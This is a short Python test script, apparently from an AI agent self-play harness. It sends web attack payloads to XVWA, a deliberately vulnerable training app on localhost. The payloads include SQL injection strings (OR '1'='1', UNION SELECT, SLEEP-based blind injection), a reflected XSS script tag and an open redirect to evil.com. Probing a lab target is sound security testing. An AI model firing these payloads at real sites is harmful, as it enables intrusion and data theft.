# -*- coding: utf-8 -*-
import sys, json
sys.path.insert(0, "/home/ubuntu")
import agentic_selfplay_vllm as A

def tp(url, param, payload):
    try:
        r = A.tool_test_param({"url": url, "param": param, "payload": payload})
        d = json.loads(r) if isinstance(r, str) and r.strip().startswith("{") else {"raw": str(r)[:150]}
        trues = {k: v for k, v in d.items() if v is True}
        return {"status": d.get("status"), "flags_true": trues}
    except Exception as e:
        return {"err": str(e)[:120]}

B = "http://localhost:8086/xvwa/vulnerabilities"
print("## XVWA sqli item (path bener) ##")
print(" item=' ->", tp(B + "/sqli/?item=1", "item", "'"))
print(" item union ->", tp(B + "/sqli/?item=1", "item", "' OR '1'='1"))
print(" item=1 UNION SELECT ->", tp(B + "/sqli/?item=1", "item", "1' UNION SELECT 1,2,3,4,5-- -"))
print("## XVWA reflected xss ##")
print(" item xss ->", tp(B + "/reflected_xss/?item=x", "item", "<script>alert(1)</script>"))
print("## XVWA sqli_blind time ##")
print(" blind sleep ->", tp(B + "/sqli_blind/?item=1", "item", "1' AND SLEEP(5)-- -"))
print("## XVWA redirect (open redirect) ##")
print(" redirect url ->", tp(B + "/redirect/?url=1", "url", "//evil.com"))
